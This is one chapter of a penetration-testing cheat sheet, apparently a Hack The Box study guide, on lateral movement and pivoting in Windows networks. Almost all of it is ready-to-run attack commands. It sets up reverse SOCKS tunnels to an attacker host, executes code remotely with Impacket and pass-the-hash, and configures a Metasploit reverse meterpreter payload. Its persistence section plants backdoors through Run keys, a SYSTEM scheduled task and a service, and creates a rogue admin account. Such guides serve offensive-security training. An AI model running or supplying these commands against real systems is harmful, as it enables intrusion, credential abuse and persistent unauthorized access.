[◀ Prev: Credential Attacks & Hash Cracking](13-credential-attacks.md) · [🏠 Index](README.md) · [Next: Post-Exploitation & Domain Dominance ▶](15-post-exploitation.md)

---

# 14 · Lateral Movement & Pivoting

## 14.1 Internal Port Forwarding

```bash
# Chisel — TCP tunnel (most common on HTB)
# Attacker server
chisel server --reverse -p 8080

# Windows target client
.\chisel.exe client ATTACKER:8080 R:socks
# Creates SOCKS5 on attacker:1080

# Access internal services via proxychains
echo 'socks5 127.0.0.1 1080' >> /etc/proxychains4.conf
proxychains evil-winrm -i 192.168.1.10 -u user -p pass
proxychains crackmapexec smb 192.168.1.0/24

# SSH dynamic proxy (if SSH creds available)
ssh -D 1080 -fNT user@$TARGET

# Netsh port forwarding (on Windows — no tools needed)
netsh interface portproxy add v4tov4 listenport=LOCAL_PORT listenaddress=0.0.0.0
connectport=REMOTE_PORT connectaddress=REMOTE_HOST
netsh interface portproxy show all
# Delete: netsh interface portproxy delete v4tov4 listenport=LOCAL_PORT
```

## 14.2 Windows Lateral Movement Techniques

```bash
# PSExec — creates service on target (noisy but reliable)
impacket-psexec domain.local/user:pass@TARGET           # Password
impacket-psexec domain.local/user@TARGET -hashes :NTLM # Hash

# WMI — no service created (stealthier)
impacket-wmiexec domain.local/user:pass@TARGET

# WinRM — if enabled
evil-winrm -i TARGET -u user -p pass

# RDP with credentials
xfreerdp /u:user /p:pass /v:TARGET /cert-ignore
xfreerdp /u:user /pth:NTLM_HASH /v:TARGET /cert-ignore /restricted-admin

# DCOM — via MMC20.Application
impacket-dcomexec domain.local/user:pass@TARGET

# SMB exec with Metasploit
# use exploit/windows/smb/psexec
# set RHOSTS TARGET
# set SMBUser user
# set SMBPass pass
# set PAYLOAD windows/x64/meterpreter/reverse_tcp
# run
```

## 14.3 Windows Persistence (Post-Exploitation Awareness)

:: Registry Run key persistence

```bash
reg add 'HKCU\SOFTWARE\Microsoft\Windows\CurrentVersion\Run' /v backdoor /t REG_SZ /d
'C:\Temp\shell.exe' /f
reg add 'HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run' /v backdoor /t REG_SZ /d
'C:\Temp\shell.exe' /f

:: Scheduled task persistence (SYSTEM level)
schtasks /create /sc onlogon /tn SysUpdate /tr 'C:\Temp\shell.exe' /ru SYSTEM /f

:: Service persistence
sc create BackdoorSvc binpath= C:\Temp\shell.exe start= auto
sc start BackdoorSvc

:: Add local admin user
net user hacker P@ssw0rd123! /add
net localgroup administrators hacker /add
net localgroup 'Remote Desktop Users' hacker /add
```

---

[◀ Prev: Credential Attacks & Hash Cracking](13-credential-attacks.md) · [🏠 Index](README.md) · [Next: Post-Exploitation & Domain Dominance ▶](15-post-exploitation.md)
